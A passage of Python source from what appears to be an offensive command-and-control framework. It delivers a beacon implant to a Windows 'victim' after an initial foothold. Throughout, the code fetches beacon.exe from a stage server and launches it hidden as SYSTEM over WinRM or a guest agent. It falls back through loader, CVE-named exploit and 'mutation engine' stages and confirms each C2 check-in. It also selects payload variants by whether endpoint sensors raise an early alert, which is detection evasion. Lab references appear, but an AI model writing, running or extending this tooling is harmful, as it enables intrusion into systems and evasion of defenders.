    _fire_ok, fire_output = _winrm_exec(target, user, password, fire, _WINRM_FIRE_TIMEOUT_S)
    tail = (fire_output or "").strip()[-300:].replace("\n", " | ")
    tlog(f"[handoff] beacon.exe fired over WinRM; launcher={tail or 'no output'}")
    return True


def _deploy_windows_beacon_agent(
    payload: dict,
    tlog: Callable[[str], None],
    sessions_dir: Path,
    target: str,
    client_id: str = "",
) -> bool:
    """Deliver the verified ``/s/beacon.exe`` through the WinBox guest agent.

    The CompressLoader stub does not reliably reflect the stage-2 beacon on
    the Win11 lab, but the standalone ``/s/beacon.exe`` is a working beacon
    (verified polling + config fetch). This stage copies it to the
    VirtIO-FS share under the expected client id (the beacon derives its id
    from its filename) and starts it as SYSTEM via the guest agent, with no
    WinRM dependency.

    Args:
        payload: Live payload mapping.
        tlog: Log callback.
        sessions_dir: Sessions directory.
        target: Victim address.
        client_id: Expected client id (also the executable stem).

    Returns:
        True when the guest agent launched the beacon, False otherwise.
    """
    import urllib.request

    from modules import winbox_gym

    status = winbox_gym.vm_status() or {}
    if str(status.get("ip", "") or "") != target:
        return False
    lhost = _stage_host(payload, target)
    http_port = str(payload.get("http_port", 8080) or 8080)
    if not lhost:
        return False
    expected = str(client_id or _handoff_client_id(target)).strip()
    if not expected:
        return False
    share = Path.home() / ".winbox" / "shared"
    if not share.is_dir():
        tlog("[handoff] guest-agent beacon: winbox share dir not found")
        return False
    dest = share / f"{_sanitize_filename(expected)}.exe"
    url = f"http://{lhost}:{http_port}/s/beacon.exe"
    try:
        with urllib.request.urlopen(url, timeout=20) as response:  # nosec B310 - local stage server URL
            data = response.read()
        dest.write_bytes(data)
    except Exception as exc:
        tlog(f"[handoff] guest-agent beacon fetch failed: {exc}")
        return False
    if not dest.is_file() or dest.stat().st_size <= 0:
        tlog("[handoff] guest-agent beacon file empty")
        return False
    guest_path = f"Z:\\{dest.name}"
    result = winbox_gym.run_cli(
        [
            "exec",
            "--timeout",
            "120",
            "powershell",
            "-NoProfile",
            "-Command",
            f"Start-Process -FilePath '{guest_path}' -WindowStyle Hidden",
        ],
        timeout=180,
    )
    if not result.get("ok"):
        tlog(f"[handoff] guest-agent beacon launch failed: {str(result.get('output'))[-200:]}")
        return False
    tlog(f"[handoff] guest-agent beacon started as SYSTEM: {guest_path} (client={expected})")
    return True


def _deploy_windows_beacon_mutation(
    payload: dict,
    tlog: Callable[[str], None],
    sessions_dir: Path,
    target: str,
    client_id: str = "",
    code_log: Callable[[str, str, str], None] | None = None,
) -> bool:
    """Run the last-resort mutation engine and deploy a promoted beacon.

    Args:
        payload: Live payload mapping.
        tlog: Log callback.
        sessions_dir: Sessions directory.
        target: Victim address.
        client_id: Expected handoff client id.
        code_log: Optional ``(language, code, title)`` display callback.

    Returns:
        True when the mutation fallback accepted and launched a candidate.
    """
    try:
        from modules.beacon_mutation.service import fallback_enabled, run_windows_mutation_fallback

        if not fallback_enabled(payload):
            tlog("[handoff] mutation fallback disabled (loop_windows_mutation_fallback)")
            return False
        recipe_id = ""
        profile: dict = {}
        try:
            from modules import sensor_priors
            from modules.loop import sensor_profile

            profile = sensor_profile.build_sensor_profile("", sessions_dir=sessions_dir)
            ranked = sensor_priors.preferred_recipes(profile)
            if ranked:
                recipe_id = str(ranked[0].get("recipe_id", "") or "")
                tlog(f"[handoff] sensor priors select recipe {recipe_id} (tier={ranked[0].get('tier')})")
        except Exception:
            recipe_id = ""
        baseline = None
        try:
            from modules import sensor_priors

            baseline = sensor_priors.field_snapshot(
                payload=payload,
                target=target,
                sessions_dir=sessions_dir,
                log=tlog,
            )
        except Exception:
            baseline = None
        deployed = bool(
            run_windows_mutation_fallback(
                payload,
                tlog,
                sessions_dir,
                target,
                client_id=client_id,
                code_log=code_log,
                recipe_id=recipe_id,
            )
        )
        if deployed and recipe_id:
            try:
                from modules import sensor_priors

                if baseline is None:
                    tlog("[handoff] field dwell telemetry baseline unavailable; observation deferred")
                else:
                    clean = sensor_priors.dwell_clean(
                        baseline=baseline,
                        payload=payload,
                        target=target,
                        sessions_dir=sessions_dir,
                        log=tlog,
                    )
                    if clean is True:
                        sensor_priors.record_field_observation(
                            recipe_id=recipe_id, profile=profile, success=True, note="dwell clean"
                        )
                    elif clean is False:
                        sensor_priors.record_field_observation(
                            recipe_id=recipe_id, profile=profile, success=False, note="early alert during dwell"
                        )
                    else:
                        tlog("[handoff] field dwell telemetry inconclusive; observation deferred")
            except Exception:
                pass
        return deployed
    except Exception as exc:
        tlog(f"[handoff] mutation fallback failed: {str(exc)[:200]}")
        return False


def _deliver_windows_beacon(
    payload: dict,
    tlog: Callable[[str], None],
    sessions_dir: Path,
    target: str,
    wait_s: float,
    code_log: Callable[[str, str, str], None] | None = None,
) -> str:
    """Try Windows delivery stages and require a real C2 check-in after each.

    Args:
        payload: Live payload mapping.
        tlog: Log callback.
        sessions_dir: Sessions directory (status markers).
        target: Victim address.
        wait_s: Check-in budget per delivery stage.
        code_log: Optional ``(language, code, title)`` display callback.

    Returns:
        The live client id, or an empty string when every stage failed.
    """
    stages: tuple[tuple[str, Callable[..., bool]], ...] = (
        ("agent_beacon", _deploy_windows_beacon_agent),
        ("compressloader", _deploy_windows_loader),
        ("CVE-2022-22077", _deploy_windows_cve22077),
        ("beacon.exe", _deploy_windows_beacon_only),
        ("mutation", _deploy_windows_beacon_mutation),
    )
    client_id = _handoff_client_id(target)
    for index, (name, deploy) in enumerate(stages):
        if index:
            late = _expected_beacon_live(target, sessions_dir, payload, client_id)
            if late:
                tlog(f"[handoff] {late} checked in before the {name} fallback; skipping further delivery")
                return late
            tlog(f"[handoff] no beacon after previous stage; trying {name} fallback")
        try:
            if name == "mutation" and code_log is not None:
                launched = bool(deploy(payload, tlog, sessions_dir, target, client_id, code_log=code_log))
            else:
                launched = bool(deploy(payload, tlog, sessions_dir, target, client_id))
        except Exception as exc:
            tlog(f"[handoff] {name} delivery raised: {exc}")
            launched = False
        if not launched:
            tlog(f"[handoff] {name} delivery did not launch")
            continue
        if name in ("beacon.exe", "agent_beacon", "mutation"):
            stage_wait = wait_s
        elif name == "compressloader":
            stage_wait = min(wait_s, _COMPRESSLOADER_CHECKIN_WAIT_S)
        else:
            stage_wait = min(wait_s, 90.0)
        live_id = _wait_for_beacon_client(target, sessions_dir, payload, stage_wait, tlog, client_id)
        if live_id:
            return live_id
        late = _live_beacon_client(target, sessions_dir, client_id)
        if late:
            tlog(f"[handoff] {name} check-in landed just after the wait; using {late} instead of a fallback")
            return late
        tlog(f"[handoff] {name} launched but no beacon check-in within {stage_wait:.0f}s")
    return ""


def _mark_loop_state(target: str, sessions_dir: Path, state: str, client_id: str = "") -> None:
    """Persist the beacon-loop lifecycle state in the handoff marker.

    Args:
        target: Host address.
        sessions_dir: Sessions directory.
        state: One of ``starting``, ``running``, ``finished`` or ``failed``.
        client_id: Live beacon client id.
    """
    try:
        marker = _marker_path(target, sessions_dir)
        data = {}
        if marker.is_file():
            data = json.loads(marker.read_text(encoding="utf-8"))
        now = time.time()
        data["loop_state"] = state
        data["updated_at"] = datetime.now(UTC).isoformat()
        if client_id:
            data["client_id"] = client_id
        if state in ("starting", "running"):
            data["loop_started_at"] = now
        else:
            data["loop_finished_at"] = now
        marker.write_text(json.dumps(data, indent=2), encoding="utf-8")
    except (OSError, ValueError):
        pass


def _loop_in_flight(target: str, sessions_dir: Path) -> bool:
    """Return True when a beacon-loop worker is still inside its lease.

    Args:
        target: Host address.
        sessions_dir: Sessions directory.

    Returns:
        True only for a fresh ``starting``/``running`` loop marker.
    """
    try:
        state = json.loads(_marker_path(target, sessions_dir).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return False
    if str(state.get("loop_state", "") or "") not in ("starting", "running"):
        return False
    try:
        started = float(state.get("loop_started_at", 0.0) or 0.0)
    except (TypeError, ValueError):
        return False
    return (time.time() - started) < LOOP_INFLIGHT_S


def _mark_status(target: str, sessions_dir: Path, status: str, client_id: str = "") -> None:
    """Update the dedupe marker status (never raises).

    Args:
        target: Host address.
        sessions_dir: Sessions directory.
        status: One of ``pending``, ``deployed``, ``failed``.
        client_id: Beacon client id once known.
    """
    try:
        marker = _marker_path(target, sessions_dir)
        state = {}
        if marker.is_file():
            state = json.loads(marker.read_text(encoding="utf-8"))
        state.update({"status": status, "updated_at": datetime.now(UTC).isoformat()})
        if client_id:
            state["client_id"] = client_id
        marker.write_text(json.dumps(state, indent=2), encoding="utf-8")
    except (OSError, ValueError):
        pass


__all__ = [
    "HANDOFF_ENV",
    "HANDOFF_FLAG",
    "POST_FOOTHOLD_GOAL",
    "already_handed_off",
    "handoff_enabled",
    "maybe_beacon_handoff",
]


def _main() -> int:
    """Run the detached handoff worker (``python -m modules.lazy_handoff --worker``)."""
    parser = argparse.ArgumentParser(description="Foothold-to-beacon handoff worker")
    parser.add_argument("--worker", action="store_true")
    parser.add_argument("--target", required=True)
    parser.add_argument("--source", default="")
    parser.add_argument("--wait-s", type=float, default=DEFAULT_DEPLOY_WAIT_S)
    parser.add_argument("--rounds", type=int, default=DEFAULT_ROUNDS)
    parser.add_argument("--task-id", default="")
    parser.add_argument("--live-client", default="")
    args = parser.parse_args()
    _handoff_worker(
        args.target,
        args.source,
        log=print,
        sessions_dir=SESSIONS_DIR,
        wait_s=args.wait_s,
        rounds=args.rounds,
        task_id=args.task_id,
        live_client=args.live_client,
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(_main())
